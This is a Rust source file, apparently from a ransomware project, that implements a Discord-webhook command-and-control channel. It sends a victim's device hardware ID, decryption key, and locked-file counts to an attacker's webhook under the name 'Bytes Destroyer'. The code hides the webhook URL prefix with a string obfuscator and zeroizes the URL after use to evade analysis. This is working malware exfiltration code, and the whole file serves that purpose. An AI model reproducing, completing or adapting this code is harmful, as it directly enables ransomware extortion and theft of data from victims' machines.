// src/c2/discord.rs
use std::{sync::OnceLock, time::Duration};
use serde_json::json;
use zeroize::Zeroize;
use crate::c2::c2_manager::{Channel, ChannelError, ExfilPayload};
use rust_code_obfuscator::obfuscate_string;

const TIMEOUT: Duration = Duration::from_secs(10);

fn print_err(e: ChannelError) {
    let s = match e {
        ChannelError::Connection => "connection error",
        ChannelError::Timeout => "request timed out",
        ChannelError::RateLimited => "rate limited",
        ChannelError::InvalidConfig => "invalid webhook",
        ChannelError::Other => "unexpected error",
    };
    eprintln!("[discord] {}", s);
}

fn map_ureq_error(e: ureq::Error) -> ChannelError {
    match e {
        ureq::Error::Timeout(_) => ChannelError::Timeout,
        ureq::Error::ConnectionFailed => ChannelError::Connection,
        ureq::Error::Io(io_err) => match io_err.kind() {
            std::io::ErrorKind::ConnectionRefused
            | std::io::ErrorKind::ConnectionReset
            | std::io::ErrorKind::ConnectionAborted => ChannelError::Connection,
            std::io::ErrorKind::TimedOut => ChannelError::Timeout,
            _ => ChannelError::Other,
        },
        _ => ChannelError::Other,
    }
}

fn classify_status(code: u16) -> ChannelError {
    match code {
        401 | 404 => ChannelError::InvalidConfig,
        429 => ChannelError::RateLimited,
        _ => ChannelError::Other,
    }
}

fn build_agent() -> ureq::Agent {
    ureq::Agent::config_builder()
        .timeout_global(Some(TIMEOUT))
        .http_status_as_error(false)
        .build()
        .new_agent()
}

/// Decrypt the webhook prefix at runtime, cache it.
fn discord_prefix() -> &'static str {
    static PREFIX: OnceLock<String> = OnceLock::new();
    PREFIX.get_or_init(|| {
        obfuscate_string!("https://discord.com/api/webhooks/").to_string()
    })
}

/// Single source of truth for the URL check.
fn is_valid_webhook_url(url: &str) -> bool {
    url.starts_with(discord_prefix())
}

pub struct DiscordWebhook {
    pub url: String,
}

impl Drop for DiscordWebhook {
    fn drop(&mut self) {
        self.url.zeroize();
    }
}

impl DiscordWebhook {
    pub fn new(url: String) -> Result<Self, ChannelError> {
        if !is_valid_webhook_url(&url) {
            return Err(ChannelError::InvalidConfig);
        }
        Ok(DiscordWebhook { url })
    }

    pub fn validate(&self) -> Result<(), ChannelError> {
        let probe = json!({
            "embeds": [{
                "title": "Surprise",
                "color": 0x3D2022
            }]
        });

        let agent = build_agent();
        let resp = agent
            .post(&self.url)
            .query("wait", "true")
            .send_json(&probe)
            .map_err(map_ureq_error)?;

        let status = resp.status().as_u16();
        if (200..300).contains(&status) {
            Ok(())
        } else {
            Err(classify_status(status))
        }
    }

    pub fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let body = json!({
            "username": "Bytes Destroyer",
            "content": "@everyone",
            "allowed_mentions": { "parse": ["everyone"] },
            "embeds": [{
                "title": "Machine Information",
                "color": 0x3D2022,
                "fields": [
                    { "name": "Device Hardware ID", "value": &p.machine_hardware_id, "inline": false },
                    { "name": "Decryption Key", "value": &p.machine_hardware_id, "inline": false },
                    { "name": "Files Locked", "value": &p.machine_hardware_id, "inline": false },
                    { "name": "Size Locked", "value": &p.machine_hardware_id, "inline": false }
                ]
            }]
        });

        let agent = build_agent();
        let resp = agent
            .post(&self.url)
            .query("wait", "true")
            .send_json(&body)
            .map_err(map_ureq_error)?;

        let status = resp.status().as_u16();
        if (200..300).contains(&status) {
            Ok(())
        } else {
            Err(classify_status(status))
        }
    }
}

pub struct DiscordChannel {
    pub url: String,
}

impl Channel for DiscordChannel {
    fn name(&self) -> &'static str {
        "discord"
    }

    fn validate(&self) -> Result<(), ChannelError> {
        // DiscordWebhook::new already validates the URL via
        // is_valid_webhook_url — no duplicate check here.
        DiscordWebhook::new(self.url.clone())
            .map_err(|e| { print_err(e); e })?
            .validate()
            .map_err(|e| { print_err(e); e })
    }

    fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let webhook = DiscordWebhook::new(self.url.clone())
            .map_err(|e| { print_err(e); e })?;
        webhook.send(p).map_err(|e| { print_err(e); e })
    }

    fn destroy(&mut self) {
        self.url.zeroize();
    }
}